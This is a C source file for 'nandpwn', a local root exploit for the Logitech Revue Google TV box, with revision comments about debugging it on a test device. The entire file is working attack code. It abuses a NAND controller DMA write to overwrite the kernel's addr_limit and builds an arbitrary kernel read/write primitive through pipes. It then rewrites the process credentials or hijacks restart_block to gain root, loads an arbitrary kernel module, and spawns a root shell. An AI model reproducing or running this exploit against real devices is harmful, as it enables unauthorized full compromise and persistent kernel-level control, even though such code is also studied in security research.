/*
 * nandpwn
 * Logitech Revue local root exploit
 *
 * Dan Rosenberg (dan.j.rosenberg@gmail.com)
 *
 * Fixed: IRQ clear before DMA, int 0x80 only after clobber
 */

#define _GNU_SOURCE

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <limits.h>
#include <errno.h>
#include <syscall.h>
#include <sys/mman.h>

/* Offset from base of thread_info to addr_limit variable */
#define LIMIT_OFFSET 24

/* Offset from base of thread_info to restart_block fptr */
#define RESTART_OFFSET 28

/* Logitech Revue is 50/50 user/kernel */
#define PAGE_OFFSET 0x80000000

/* Offset in vdso to sysenter return address */
#define VDSO_OFFSET 0x424

typedef int __attribute__((regparm(3))) (* _commit_creds)(unsigned long cred);
typedef unsigned long __attribute__((regparm(3))) (* _prepare_kernel_cred)(unsigned long cred);
_commit_creds commit_creds;
_prepare_kernel_cred prepare_kernel_cred;

int fds[2];

/* Module read buffer. Lives in .bss so it's always mapped and avoids
 * putting 256 KiB on the main thread stack. Populated BEFORE the DMA
 * when -m is passed; post-DMA code never touches NAND to fetch it. */
static char g_ko_buf[262144];
static int g_ko_total = 0;

/* Forward declarations */
int fake_sys(int sys, int arg1, int arg2, int arg3);
int clobber(unsigned long addr, unsigned int pageno);
int setup(void);
unsigned long get_kstack(void);

/* simple payload */
static int __attribute__((regparm(3))) getroot()
{

	commit_creds(prepare_kernel_cred(0));
	return 0;
}

unsigned long get_kernel_addr(char *name)
{

	FILE *f;
	unsigned long addr;
	char dummy;
	char sname[512];
	int ret;

	f = fopen("/proc/kallsyms", "r");
	if (f == NULL)
		return 0;

	ret = 0;
	while(ret != EOF) {
		ret = fscanf(f, "%p %c %s\n", (void **)&addr, &dummy, sname);
		if (!strcmp(name, sname)) {
			printf("[+] %s resolved to %p\n", name, (void *)addr);
			fclose(f);
			return addr;
		}
	}

	fclose(f);
	return 0;
}

/* We need to use int 0x80 instead of sysenter because we've
 * clobbered the sysenter_return function pointer */
int fake_sys(int sys, int arg1, int arg2, int arg3)
{

	int ret;

        asm(    "movl %1, %%eax;\n"
                "movl %2, %%ebx;\n"
                "movl %3, %%ecx;\n"
                "movl %4, %%edx;\n"
                "int $0x80;\n"
                "movl %%eax, %0;\n"
                : "=r"(ret)
                : "m"(sys), "m"(arg1), "m"(arg2), "m"(arg3)
                : "eax", "ebx", "ecx", "edx");

        return ret;

}

/* Trace fd: opened BEFORE DMA while kernel is clean, written
 * via fake_sys AFTER DMA. Gated on NANDPWN_TRACE=1 env var so
 * trace syscalls don't destabilize the exploit when not needed. */
static int trace_fd = -1;
static int trace_enabled = 0;

static void trace_mark(const char *s, int len)
{
	if (trace_enabled && trace_fd >= 0) {
		fake_sys(__NR_write, trace_fd, (int)s, len);
	}
}

/* Write a string using only int 0x80 (safe after clobber).
 * No fsync: the only path where it had any effect was stdout on
 * /data (NAND) right after we reprogrammed the NAND controller,
 * which was itself the hazard the fsync was trying to paper over. */
static void safe_write(const char *s, int len)
{
	fake_sys(__NR_write, 1, (int)s, len);
}

/* Pipe-based arbitrary kernel read/write. Works only while
 * thread_info.addr_limit is KERNEL_DS (0xFFFFFFFF), i.e. between the
 * NAND DMA clobber and the explicit USER_DS restore in data_only_root.
 *
 * Write side: sys_write(fds[1], buf, n) copies from `buf` into the
 * pipe's internal page. With buf = a kernel address, that is a read
 * of kernel memory.
 * Read side:  sys_read(fds[0], buf, n) copies from the pipe into `buf`.
 * With buf = a kernel address, that is a write to kernel memory.
 *
 * All via int 0x80: no SYSENTER, no kernel-side code we injected. */
static int kread_n(unsigned long kaddr, void *ubuf, int n)
{
	int w = fake_sys(__NR_write, fds[1], (int)kaddr, n);
	if (w != n) return w;
	return fake_sys(__NR_read, fds[0], (int)ubuf, n);
}

static int kwrite_n(unsigned long kaddr, const void *ubuf, int n)
{
	int w = fake_sys(__NR_write, fds[1], (int)ubuf, n);
	if (w != n) return w;
	return fake_sys(__NR_read, fds[0], (int)kaddr, n);
}

/* 8-char lowercase hex, no prefix, no nul */
static void u32_to_hex(unsigned long v, char *buf)
{
	int i;
	for (i = 0; i < 8; i++) {
		int nib = (v >> ((7 - i) * 4)) & 0xf;
		buf[i] = nib < 10 ? ('0' + nib) : ('a' + nib - 10);
	}
}

int getprivs(unsigned long kstack, unsigned long vdso)
{

	int ret;
	unsigned long target = kstack + RESTART_OFFSET;
	unsigned long vals[9];

	memset(vals, 0, sizeof(vals));

	vals[0] = (unsigned long)&getroot;
	vals[8] = vdso;

	/* Overwrite restart_block and sysenter_return function
	 * pointers */
	int wret, rret;
	trace_mark("pipe_write\n", 11);
	wret = fake_sys(__NR_write, fds[1], (int)&vals, 36);
	trace_mark("pipe_read\n", 10);
	rret = fake_sys(__NR_read, fds[0], (int)target, 36);

	if (rret != 36) {
		trace_mark("pipe_FAIL\n", 10);
		safe_write("[D] pipe read FAILED\n", 21);
		return -1;
	}

	trace_mark("restart_block_ok\n", 17);
	safe_write("[+] restart_block overwritten\n", 30);

	/* Trigger restart_syscall via int 0x80 */
	trace_mark("restart_syscall\n", 16);
	fake_sys(__NR_restart_syscall, 0, 0, 0);

	trace_mark("survived_restart\n", 17);
	safe_write("[*] survived restart\n", 21);

	return 0;

}

/* Data-only privilege escalation.
 *
 * Replaces the restart_block/getroot path. Does NOT call any user-mapped
 * function in ring 0 and does NOT consult restart_block or sysenter_return.
 * Uses the pipe primitive end-to-end.
 *
 * Also does NOT write to /data (or anywhere on the filesystem): any NAND
 * write post-DMA kills the box, even from an exec'd clean root process
 * (parent-session bench, 2026-12-24). The only sinks this function uses
 * are the pipe primitive (anonymous, in-RAM) and safe_write() to stdout
 * (the caller is expected to point stdout at adb or another non-NAND fd).
 *
 * Preconditions:
 *   - thread_info.addr_limit at kstack+24 is 0xFFFFFFFF (DMA clobbered it)
 *   - pipe fds[] open
 *   - shell uid is 2000 (Android AID_SHELL on Google TV)
 *
 * Steps:
 *   1. kread 4 bytes at kstack+0 -> task_struct* (thread_info.task is
 *      untouched; DMA started at kstack+24).
 *   2. kread 0x500 bytes starting at task -> dump.
 *   3. Scan dump for a kernel-heap pointer P (0x80000000..0xbfffffff)
 *      such that *(P+0) is a plausible refcount (1..0x10000) AND
 *      *(P+4) == 2000 (uid) AND *(P+20) == 2000 (euid). P = &current->cred
 *      (or &current->real_cred — they usually point at the same cred).
 *   4. kwrite 68 bytes at cred+4:
 *        off  0..31 : zeros (uid/gid/suid/sgid/euid/egid/fsuid/fsgid)
 *        off 32..35 : zero (securebits)
 *        off 36..67 : 0xFF (cap_inheritable/permitted/effective/bset, 8 B each)
 *   5. kwrite do_no_restart_syscall at kstack+28, zero 32 B after it.
 *      A later restart_syscall returns -EINTR instead of faulting on 0xFF.
 *      (Skipped if the symbol didn't resolve — box-survival only matters
 *      if init_module happens to leave a restartable syscall pending.)
 *   6. kwrite vdso_restore at kstack+60 -> sysenter_return back to vdso.
 *   7. LAST: kwrite 0x80000000 at kstack+24 -> addr_limit back to USER_DS.
 *      The access_ok check on the read-side destination is evaluated with
 *      the still-KERNEL_DS addr_limit before the copy lands the new value,
 *      so this write succeeds and then the primitive stops working.
 */
static int data_only_root(unsigned long kstack, unsigned long vdso_restore,
			  unsigned long do_no_restart)
{
	unsigned long task = 0;
	unsigned char tbuf[0x500];
	int r, i;
	char hex[8];
	unsigned long cred = 0;

	/* 1. Read task pointer. Print the primitive's returns and the raw
	 * value BEFORE the range check so a failure here is diagnosable. */
	{
		int w = fake_sys(__NR_write, fds[1], (int)kstack, 4);
		int rd = fake_sys(__NR_read, fds[0], (int)&task, 4);
		char dbuf[8];
		safe_write("[D] D: kread kstack w=", 22);
		u32_to_hex((unsigned long)w, dbuf);
		safe_write(dbuf, 8);
		safe_write(" r=", 3);
		u32_to_hex((unsigned long)rd, dbuf);
		safe_write(dbuf, 8);
		safe_write(" task=0x", 8);
		u32_to_hex(task, dbuf);
		safe_write(dbuf, 8);
		safe_write("\n", 1);
		r = (w == 4 && rd == 4) ? 4 : (rd < 0 ? rd : (w < 0 ? w : 0));
	}
	if (r != 4 || task < 0x80000000UL || task >= 0xc0000000UL) {
		safe_write("[-] D: bad task ptr (see kread line above)\n", 43);
		return -1;
	}

	/* 2. Dump task_struct */
	r = kread_n(task, tbuf, sizeof(tbuf));
	if (r != (int)sizeof(tbuf)) {
		safe_write("[-] D: task dump failed\n", 24);
		return -1;
	}

	/* 3. Find cred pointer. Skip the first 8 bytes (state, stack) which
	 * never hold a cred pointer. 4-byte aligned scan. */
	for (i = 8; i < (int)(sizeof(tbuf) - 4); i += 4) {
		unsigned long cand;
		memcpy(&cand, tbuf + i, 4);
		if (cand < 0x80000000UL || cand >= 0xc0000000UL) continue;
		unsigned long ref, uid, euid;
		if (kread_n(cand + 0, &ref, 4) != 4) continue;
		if (ref == 0 || ref > 0x10000) continue;
		if (kread_n(cand + 4, &uid, 4) != 4) continue;
		if (uid != 2000) continue;
		if (kread_n(cand + 20, &euid, 4) != 4) continue;
		if (euid != 2000) continue;
		cred = cand;
		safe_write("[D] D: cred=0x", 14);
		u32_to_hex(cred, hex);
		safe_write(hex, 8);
		safe_write(" @ task+0x", 10);
		u32_to_hex((unsigned long)i, hex);
		safe_write(hex + 4, 4);
		safe_write("\n", 1);
		break;
	}
	if (!cred) {
		safe_write("[-] D: cred not found\n", 22);
		return -1;
	}

	/* 4. Zero uids/securebits, max caps */
	{
		unsigned char payload[68];
		memset(payload, 0, 36);
		memset(payload + 36, 0xff, 32);
		if (kwrite_n(cred + 4, payload, 68) != 68) {
			safe_write("[-] D: cred write failed\n", 25);
			return -1;
		}
	}

	/* 5. Sanitize restart_block only if we have a target */
	if (do_no_restart) {
		unsigned long rbuf[9];
		memset(rbuf, 0, sizeof(rbuf));
		rbuf[0] = do_no_restart;
		if (kwrite_n(kstack + 28, rbuf, 36) != 36) {
			safe_write("[-] D: restart_block restore failed\n", 36);
			/* not fatal */
		}
	}

	/* 6. Restore sysenter_return at kstack+60 */
	{
		unsigned long ser = vdso_restore;
		if (kwrite_n(kstack + 60, &ser, 4) != 4) {
			safe_write("[-] D: sysenter_return restore failed\n", 38);
		}
	}

	/* 7. LAST: restore addr_limit = USER_DS */
	{
		unsigned long user_ds = 0x80000000UL;
		if (kwrite_n(kstack + 24, &user_ds, 4) != 4) {
			safe_write("[-] D: addr_limit restore failed\n", 33);
			/* continue — we still have creds, int 0x80 still works */
		}
	}

	safe_write("[+] D: data-only root done\n", 27);
	return 0;
}

int main(int argc, char * argv[])
{

	int ret, i;
	unsigned long phys, kstack, vdso;
	unsigned long do_no_restart = 0;

	/* Flag parse. All flags must come before any -m or sh-c arg.
	 *   -D         : data-only cred route (vs. restart_block/getroot)
	 *   -P PATHS   : comma-separated list of files to pre-cache (open+
	 *                read into page cache) BEFORE the DMA, so post-DMA
	 *                reads of them don't touch the NAND controller. */
	int data_only = 0;
	int arg_start = 1;
	char *preload_paths = 0;
	while (argc > arg_start && argv[arg_start][0] == '-'
	       && argv[arg_start][1] != 'm' && argv[arg_start][1] != 0) {
		if (argv[arg_start][1] == 'D' && argv[arg_start][2] == 0) {
			data_only = 1;
			arg_start++;
		} else if (argv[arg_start][1] == 'P' && argv[arg_start][2] == 0
			   && argc > arg_start + 1) {
			preload_paths = argv[arg_start + 1];
			arg_start += 2;
		} else {
			break;
		}
	}
	printf("[D] data_only=%d preload=%s\n",
	       data_only, preload_paths ? preload_paths : "(none)");
	fflush(stdout);

	/* Note -m path/params now so we can read the .ko BEFORE the DMA. */
	char *ko_path = 0;
	char *ko_params = "";
	if (argc > arg_start + 1 && argv[arg_start][0] == '-'
	    && argv[arg_start][1] == 'm') {
		ko_path = argv[arg_start + 1];
		ko_params = (argc > arg_start + 2) ? argv[arg_start + 2] : "";
	}

	/* Lock all pages in RAM so demand-paging never hits NAND
	 * during the exploit. Then wait for boot activity to settle. */
	{
		int ml = mlockall(MCL_CURRENT | MCL_FUTURE);
		printf("[D] mlockall=%d e=%d\n", ml, ml < 0 ? errno : 0);
		fflush(stdout);
	}

	/* Read our entire binary to warm the page cache. mlockall
	 * likely fails (Android RLIMIT_MEMLOCK ~64K < binary size).
	 * This ensures NO demand paging from NAND during exploit. */
	{
		int exefd = open("/proc/self/exe", O_RDONLY);
		if (exefd >= 0) {
			char waste[4096];
			int nb = 0;
			while (read(exefd, waste, 4096) > 0) nb++;
			close(exefd);
			printf("[D] warmed %d pages\n", nb);
		}
		fflush(stdout);
	}
	printf("[D] sleeping 20s...\n");
	fflush(stdout);
	sleep(20);
	/* Re-warm after sleep (pages may have been evicted) */
	{
		int exefd = open("/proc/self/exe", O_RDONLY);
		if (exefd >= 0) {
			char waste[4096];
			while (read(exefd, waste, 4096) > 0) {}
			close(exefd);
		}
	}
	printf("[D] awake\n");
	fflush(stdout);

	/* Resolve kernel symbols */
	commit_creds = (_commit_creds)get_kernel_addr("commit_creds");
	fflush(stdout);
	prepare_kernel_cred = (_prepare_kernel_cred)get_kernel_addr("prepare_kernel_cred");
	fflush(stdout);
	if (data_only) {
		do_no_restart = get_kernel_addr("do_no_restart_syscall");
		fflush(stdout);
	}

	/* Read vdso base from /proc/self/auxv (AT_SYSINFO_EHDR=33).
	 * Avoids fgets demand-paging crash from /proc/self/maps. */
	{
		int auxfd;
		unsigned long auxv[2];
		vdso = 0;

		auxfd = open("/proc/self/auxv", O_RDONLY);
		if (auxfd < 0) {
			printf("[-] Failed to open auxv.\n");
			return -1;
		}
		while (read(auxfd, auxv, 8) == 8) {
			if (auxv[0] == 33) { /* AT_SYSINFO_EHDR */
				vdso = auxv[1];
				break;
			}
			if (auxv[0] == 32) { /* AT_SYSINFO (fallback) */
				vdso = auxv[1] & ~0xFFF;
			}
			if (auxv[0] == 0) break;
		}
		close(auxfd);
	}

	if (!vdso) {
		printf("[-] Failed to resolve vdso.\n");
		return -1;
	}

	printf("[*] Resolved vdso to %lx\n", vdso);
	fflush(stdout);

	vdso += VDSO_OFFSET;

	/* Setup for our leak */
	ret = setup();

	if(ret < 0) {
		printf("[*] Setup for kstack leak failed.\n");
		return -1;
	}

	printf("[D] step: kstack leak\n"); fflush(stdout);

	/* Get our kernel stack base address using libkstack */
	kstack = get_kstack();
	printf("[*] Kernel stack found at: %lx\n", kstack);
	fflush(stdout);

	phys = kstack - PAGE_OFFSET + LIMIT_OFFSET;

	printf("[*] Clobbering physical address %lx\n", phys);
	fflush(stdout);

	/* Pre-read the .ko into g_ko_buf BEFORE the DMA. Post-DMA NAND
	 * reads crash the box (the NAND controller state is undefined
	 * after our DMA), and init_module(2) takes a userspace pointer,
	 * so it doesn't matter where the bytes came from — only that
	 * they're in RAM by the time we need them. */
	if (ko_path) {
		int kofd = open(ko_path, O_RDONLY);
		if (kofd < 0) {
			printf("[-] pre-DMA open %s failed, errno=%d\n",
			       ko_path, errno);
			fflush(stdout);
			return -1;
		}
		int n;
		do {
			n = read(kofd, g_ko_buf + g_ko_total,
				 (int)sizeof(g_ko_buf) - g_ko_total);
			if (n > 0) g_ko_total += n;
		} while (n > 0 && g_ko_total < (int)sizeof(g_ko_buf));
		close(kofd);
		printf("[D] pre-DMA read %d bytes of %s\n", g_ko_total, ko_path);
		fflush(stdout);
		if (g_ko_total <= 0) {
			printf("[-] empty .ko\n"); fflush(stdout);
			return -1;
		}
	}

	/* Pre-cache -P paths. Walk each path, open+read it fully, close.
	 * Discards the data — we just want pages and dentries hot. Any
	 * errors are non-fatal (best-effort warming). */
	if (preload_paths) {
		char tmp[4096];
		int pi = 0, len = 0;
		while (preload_paths[len]) len++;
		while (pi < len) {
			int start = pi;
			while (pi < len && preload_paths[pi] != ',') pi++;
			int plen = pi - start;
			if (plen > 0 && plen < (int)sizeof(tmp)) {
				memcpy(tmp, preload_paths + start, plen);
				tmp[plen] = 0;
				int pfd = open(tmp, O_RDONLY);
				if (pfd >= 0) {
					char waste[4096];
					int nb = 0, nn;
					while ((nn = read(pfd, waste, sizeof(waste))) > 0)
						nb += nn;
					close(pfd);
					printf("[D] pre-cached %d bytes from %s\n", nb, tmp);
				} else {
					printf("[-] pre-cache open %s errno=%d\n", tmp, errno);
				}
				fflush(stdout);
			}
			if (pi < len) pi++;  /* skip the comma */
		}
	}

	/* Allocate pipe BEFORE clobber (musl functions use SYSENTER
	 * which dies after clobber corrupts sysenter_return) */
	pipe(fds);

	/* Trace gated on NANDPWN_TRACE=1. Without it, zero extra
	 * post-DMA syscalls — identical to b946e21 behavior.
	 *
	 * HAZARD: parent-session bench evidence (2026-12-24) shows that
	 * ANY write to /data post-DMA kills the box, even from an exec'd
	 * clean root process. Setting NANDPWN_TRACE=1 therefore drives
	 * the box toward a wedge for diagnostic value. Do not enable on
	 * a run you need to survive. O_SYNC removed (was: 0x1000) because
	 * forcing NAND flushes on every trace_mark was the fastest killer. */
	{
		char *tv = getenv("NANDPWN_TRACE");
		if (tv && tv[0] == '1') {
			trace_enabled = 1;
			trace_fd = open("/data/local/tmp/nandpwn_trace.log",
					O_WRONLY | O_CREAT | O_TRUNC, 0644);
			if (trace_fd >= 0)
				write(trace_fd, "pre_dma\n", 8);
		}
	}

	/* Page 0x268c is erased (all 0xFF) — confirmed by scan.
	 * addr_limit becomes 0xFFFFFFFF = full kernel access.
	 * ONE DMA only: multiple NAND controller accesses crash the box. */
	clobber(phys, 0x268c);

	/* After DMA: only int 0x80 syscalls (SYSENTER return is corrupted).
	 * Go straight to getprivs — no probing. */
	trace_mark("post_dma\n", 9);
	safe_write("[D] post-DMA\n", 13);

	/* Quick uid sanity check right after DMA, before restart_block.
	 * Should still be shell (2000). If garbage, kernel is too broken. */
	{
		int pre_uid = fake_sys(__NR_getuid32, 0, 0, 0);
		trace_mark("pre_uid=", 8);
		{
			char ub[16]; int ui = 0;
			int v = pre_uid;
			if (v == 0) { ub[ui++] = '0'; }
			else {
				char tmp[12]; int ti = 0;
				while (v > 0) { tmp[ti++] = '0' + v % 10; v /= 10; }
				while (ti > 0) ub[ui++] = tmp[--ti];
			}
			ub[ui++] = '\n';
			trace_mark(ub, ui);
		}
	}

	/* Get root. Default path uses restart_block + getroot (ring-0
	 * execution of user-mapped code). -D takes the data-only route:
	 * writes cred fields directly via the pipe primitive, then restores
	 * addr_limit/sysenter_return so later syscalls (sys_init_module, sh)
	 * see a sane thread_info. */
	if (data_only) {
		trace_mark("data_only_enter\n", 16);
		ret = data_only_root(kstack, vdso, do_no_restart);
		trace_mark("data_only_done\n", 15);
	} else {
		trace_mark("getprivs_enter\n", 15);
		ret = getprivs(kstack, vdso);
		trace_mark("getprivs_done\n", 14);
	}

	/* Check uid via int 0x80 */
	int uid = fake_sys(__NR_getuid32, 0, 0, 0);
	trace_mark("post_uid=", 9);
	{
		char ub[16]; int ui = 0;
		int v = uid;
		if (v == 0) { ub[ui++] = '0'; }
		else {
			char tmp[12]; int ti = 0;
			while (v > 0) { tmp[ti++] = '0' + v % 10; v /= 10; }
			while (ti > 0) ub[ui++] = tmp[--ti];
		}
		ub[ui++] = '\n';
		trace_mark(ub, ui);
	}

	if (uid == 0) {
		trace_mark("got_root\n", 9);
		safe_write("[+] Got root!\n", 14);

		/* Dump capabilities from /proc/self/status for diagnostics */
		{
			int sfd = fake_sys(__NR_open, (int)"/proc/self/status", 0, 0);
			if (sfd >= 0) {
				char sbuf[1024];
				int sn = fake_sys(__NR_read, sfd, (int)sbuf, 1023);
				fake_sys(__NR_close, sfd, 0, 0);
				if (sn > 0) {
					sbuf[sn] = 0;
					/* Find and print Uid, Gid, Cap lines */
					int si;
					for (si = 0; si < sn; si++) {
						int match = 0;
						if (si+3 < sn) {
							if (sbuf[si] == 'C' && sbuf[si+1] == 'a' && sbuf[si+2] == 'p')
								match = 1;
							if (sbuf[si] == 'U' && sbuf[si+1] == 'i' && sbuf[si+2] == 'd')
								match = 1;
							if (sbuf[si] == 'G' && sbuf[si+1] == 'i' && sbuf[si+2] == 'd')
								match = 1;
						}
						if (match) {
							int end = si;
							while (end < sn && sbuf[end] != '\n') end++;
							if (end < sn) end++;
							safe_write(&sbuf[si], end - si);
						}
					}
				}
			}
		}

		/* -m /path/to.ko [params]: load module via init_module(2)
		 * directly. The .ko has already been read into g_ko_buf
		 * BEFORE the DMA (see pre-read block above) so nothing
		 * post-DMA touches the NAND controller. */
		if (ko_path) {
			int ko_len = 0;
			while (ko_path[ko_len]) ko_len++;

			safe_write("[*] loading module: ", 20);
			safe_write(ko_path, ko_len);
			safe_write("\n", 1);

			{
				char nb[32];
				int ni = 0, t = g_ko_total;
				if (t == 0) { nb[ni++] = '0'; }
				else {
					char tmp[16]; int ti = 0;
					while (t > 0) { tmp[ti++] = '0' + t % 10; t /= 10; }
					while (ti > 0) nb[ni++] = tmp[--ti];
				}
				safe_write("[*] pre-read ", 13);
				safe_write(nb, ni);
				safe_write(" bytes\n", 7);
			}

			trace_mark("init_module_calling\n", 20);
			int mr = fake_sys(128, (int)g_ko_buf, g_ko_total, (int)ko_params);
			trace_mark("init_module_returned=", 21);
			{
				char rb[16]; int ri = 0;
				int v = mr < 0 ? -mr : mr;
				if (mr < 0) { trace_mark("-", 1); }
				if (v == 0) { rb[ri++] = '0'; }
				else {
					char tmp[12]; int ti = 0;
					while (v > 0) { tmp[ti++] = '0' + v % 10; v /= 10; }
					while (ti > 0) rb[ri++] = tmp[--ti];
				}
				rb[ri++] = '\n';
				trace_mark(rb, ri);
			}
			if (mr == 0) {
				trace_mark("done\n", 5);
				safe_write("[+] module loaded\n", 18);
			} else {
				safe_write("[-] init_module = ", 18);
				char eb[16]; int ei = 0;
				int v = mr < 0 ? -mr : mr;
				if (mr < 0) { safe_write("-", 1); }
				if (v == 0) { eb[ei++] = '0'; }
				else {
					char tmp[16]; int ti = 0;
					while (v > 0) { tmp[ti++] = '0' + v % 10; v /= 10; }
					while (ti > 0) eb[ei++] = tmp[--ti];
				}
				safe_write(eb, ei);
				safe_write("\n", 1);
			}
			fake_sys(__NR_exit, mr != 0 ? 1 : 0, 0, 0);
		}

		/* Brief sleep before shell exec (not needed for -m) */
		{
			struct { long sec; long nsec; } ts = { 2, 0 };
			fake_sys(__NR_nanosleep, (int)&ts, 0, 0);
		}

		/* exec shell via int 0x80.
		 * If argv[1] given, pass it via sh -c (musl CRT opens
		 * /dev/null on fd 0 when adb closes it before exec). */
		{
			char *sh = "/system/bin/sh";
			char *argvp[4];
			char *envp[] = { (char *)0 };
			if (argc > arg_start) {
				argvp[0] = sh;
				argvp[1] = "-c";
				argvp[2] = argv[arg_start];
				argvp[3] = (char *)0;
			} else {
				argvp[0] = sh;
				argvp[1] = (char *)0;
			}
			fake_sys(__NR_execve, (int)sh, (int)argvp, (int)envp);
		}

		safe_write("[-] Failed to spawn shell\n", 26);
	}

	safe_write("[-] Failed to get root.\n", 24);
	fake_sys(__NR_exit, 1, 0, 0);

	return 1;
}
